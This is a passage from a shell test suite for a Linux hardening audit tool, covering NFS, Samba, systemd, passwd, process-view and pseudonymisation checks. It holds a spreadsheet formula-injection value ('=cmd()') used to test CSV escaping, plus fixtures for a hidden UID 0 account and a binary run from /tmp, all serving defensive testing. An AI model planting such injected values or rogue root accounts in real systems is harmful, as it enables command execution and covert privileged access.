    . "$W/sh.sh"; collect_shares_t
}
printf '/srv/a 10.0.0.1(rw) \\\n   *(rw,no_root_squash)\n/srv/all   # everyone\n/srv/v6 ::/0(ro)\n"/srv/my share" -ro,sync 10.0.0.2 10.0.0.3(rw)\n/srv/dom *.corp.lan(ro)\n' > "$W/exports"
printf '[GLOBAL]\n guest ok = Yes\n[pub]\n path = /p\n read only = no\n[priv]\n guest ok = no\n writable = yes\n writable = no\n' > "$W/smb.conf"; shares
eq "NFS exports" "/srv/a>10.0.0.1:rw:|/srv/a>*:rw,no_root_squash:no_root_squash; exported to any host; read-write to a wildcard|/srv/all>*::exported to any host|/srv/v6>::/0:ro:exported to any host|/srv/my share>10.0.0.2:ro,sync:|/srv/my share>10.0.0.3:ro,sync,rw:|/srv/dom>*.corp.lan:ro:|" \
    "$(awk -F '\t' '{ printf "%s>%s:%s:%s|", $1, $2, $3, $4 }' "$W/nfs.tsv")"
eq "Samba: defaults of [global], last value wins" "pub yes yes|priv no no|" "$(awk -F '\t' '{ printf "%s %s %s|", $1, $3, $4 }' "$W/smb.tsv")"
printf 'Storage=persistent\n' > "$W/main.conf"; printf '[Journal]\nStorage=volatile\n' > "$W/drop.conf"
eq "systemd: drop-in overrides the main file" volatile "$(cfg_last Storage "$W/main.conf" "$W/drop.conf")"; eq "systemd: main file alone" persistent "$(cfg_last Storage "$W/main.conf" "$W/none")"
setup; printf 'root:x:0:0::/root:/bin/sh\nhidden:x:0:0::/root:/bin/sh' > "$W/passwd"; SUDOERS_OK=0; LASTLOG_SRC=""; SHADOW_OK=0
sed -n '/^    while IFS=: read -r _n _x/,/^    done < \/etc\/passwd/p' "$HERE/lib/collect.sh" | sed "s#< /etc/passwd#< $W/passwd#" > "$W/pw.sh"; _akf=""; : > "$W/accounts.tsv"; : > "$W/admins.tsv"
# shellcheck disable=SC1091
ADMIN_GROUPS=sudo; . "$W/pw.sh" 2>/dev/null; eq "last account without a final newline" "root hidden " "$(cut -f1 "$W/admins.tsv" | tr '\n' ' ')"
DNS_DOMAIN=corp.lan; REALM=""; SUDO_USER=""; DIR_DOMAIN=corp.lan; : > "$W/dir_users.tsv"; : > "$W/proc_users.tsv"; : > "$W/sudoers.tsv"
sed -n '/^build_mapping() {/,/^}/p' "$HERE/lib/report.sh" | sed "s#/etc/passwd#$W/passwd#g; s/^build_mapping()/build_mapping_t()/" > "$W/bm.sh"
# shellcheck disable=SC1091
. "$W/bm.sh"; build_mapping_t; MAPF="$W/map.tsv"
eq "-p: second UID 0 account and LDAP name replaced" '"USER-01 cn=x,dc=domain,dc=example root"' "$(jstr "hidden cn=x,dc=corp,dc=lan root")"; MAPF=""
# a program that only borrows the name of this script is judged; the real parent and children are not
setup; printf '%s\tsh\t/bin/dash\t0\t\tsh hardenaudit-linux.sh\t50\t1\t0\tno\tS\tno\tno\n50\tsudo\t/usr/bin/sudo\t0\t\tsudo sh hardenaudit-linux.sh\t1\t1\t0\tno\tS\tno\tno\n60\tx\t/tmp/x\t0\t\t/tmp/x hardenaudit-linux.sh\t1\t1\t0\tno\tS\tno\tno\n61\tawk\t/tmp/awk\t0\t\tawk\t%s\t1\t0\tno\tS\tno\tno\n' "$$" "$$" > "$W/procs.tsv"
collect_processes_view 2>/dev/null; eq "only this audit is left out" "50 this audit|60 runs from a user-writable folder;|61 this audit|" "$(awk -F '\t' -v me="$$" '$1 != me { printf "%s %s|", $1, $15 }' "$W/proc_view.tsv")"
printf 'a\377b caf\303\251 \360\237\220\247 \303\n' > "$W/u.tsv"; MAPF=""
eq "invalid UTF-8 replaced, valid kept" "$(printf '[{"T":"a\357\277\275b caf\303\251 \360\237\220\247 \357\277\275"}]')" "$(tsvjson "$W/u.tsv" T:s)"
printf 'HA-1\tC\tN\tLow\tFailed\t=cmd()\tr\nHA-2\tC\tN\tLow\tFailed\tok=1\tr\n' > "$W/findings.tsv"; write_csv "$W/f.csv"
eq "CSV: no spreadsheet formula" "'=cmd()|ok=1|" "$(sed 1d "$W/f.csv" | awk -F '","' '{ printf "%s|", $6 }')"

# ------------------------------------------------------------------ pseudonyms
setup
printf 'web\tUSER-01\napps\tUSER-02\nHigh\tUSER-03\nsrv\tHOST-01\nsrv-db\tHOST-02\nUSER\tUSER-04\n20231234\tUSER-05\nana\tUSER-06\n' > "$W/map.tsv"
printf 'web\tHigh\t/home/web and /home/website, srv-db then srv; ana banana USER 20231234 "q\\x"\tweb|apps|x\n' > "$W/v.tsv"
MAPF="$W/map.tsv"; _j=$(tsvjson "$W/v.tsv" "web:s,Severity:e,Text:s,List:l" 2>/dev/null)
eq "values replaced, keys and vocabulary kept" '[{"web":"USER-01","Severity":"High","Text":"/home/USER-01 and /home/website, HOST-02 then HOST-01; USER-06 banana USER-04 USER-05 \"q\\x\"","List":["USER-01","USER-02","x"]}]' "$_j"
eq "single value replaced" '"HOST-01.lan"' "$(jstr "srv.lan")"
command -v jraw >/dev/null 2>&1 && eq "fixed vocabulary kept" '"High"' "$(jraw High)"
MAPF=""; eq "no mapping without -p" '"srv.lan"' "$(jstr "srv.lan")"

printf '%s tests, %s failed (sh: %s, awk: %s)\n' "$N" "$BAD" "$(readlink /proc/$$/exe 2>/dev/null || echo '?')" "${HA_TEST_AWK:-$(readlink -f "$(command -v awk)")}"
[ "$BAD" = 0 ]
